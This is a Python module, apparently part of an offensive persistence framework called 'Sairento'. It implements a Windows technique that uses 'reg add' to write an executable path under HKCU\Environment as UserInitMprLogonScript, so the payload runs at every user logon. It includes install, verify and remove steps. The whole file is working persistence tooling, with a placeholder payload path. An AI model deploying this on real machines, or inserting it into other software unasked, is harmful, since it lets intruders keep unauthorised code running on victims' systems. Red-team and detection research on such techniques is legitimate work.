"""Windows HKCU Environment variable persistence."""

from __future__ import annotations

import re
from typing import Dict, List

from ..base import (
    SairentoTechnique,
    name_param,
    no_quotes_newlines,
    payload_param,
    require_regex,
)
from ...core.models import Param, ShellStep, Step

ENV_KEY = r"HKCU\Environment"
VAR_RE = r"^[A-Za-z_][A-Za-z0-9_]*$"


class EnvVarTechnique(SairentoTechnique):
    id = "win-env-var"
    name = "User Environment Variable (HKCU)"
    platform = "windows"
    privilege = "user"
    difficulty = 1
    summary = (
        "Sets a value under HKCU\\Environment. Naming it UserInitMprLogonScript "
        "(the default) makes Windows run the executable path at logon for this user."
    )
    params = [
        name_param(),
        Param(
            "var_name",
            "Environment variable",
            default="UserInitMprLogonScript",
            help="Value name under HKCU\\Environment; UserInitMprLogonScript triggers at logon",
            required=True,
            identity=True,
        ),
        payload_param(r"C:\Tools\payload.exe"),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        errors: List[str] = []
        require_regex(
            params,
            "var_name",
            VAR_RE,
            "parameter 'var_name' must start with a letter/underscore and use only letters, digits or '_'",
            errors,
        )
        errors.extend(no_quotes_newlines(params, ["payload"]))
        return errors

    def install_steps(self, ctx, params) -> List[Step]:
        var = params["var_name"].strip()
        payload = params["payload"]
        return [
            ShellStep(
                f'reg add "{ENV_KEY}" /v "{var}" /t REG_SZ /d "{payload}" /f',
                "Set HKCU Environment value",
            )
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        var = params["var_name"].strip()
        return [
            ShellStep(
                f'reg delete "{ENV_KEY}" /v "{var}" /f >nul 2>&1',
                "Delete HKCU Environment value",
                ignore_error=True,
            )
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        var = params["var_name"].strip()
        return [
            ShellStep(f'reg query "{ENV_KEY}" /v "{var}" >nul 2>&1', "Query HKCU Environment value")
        ]
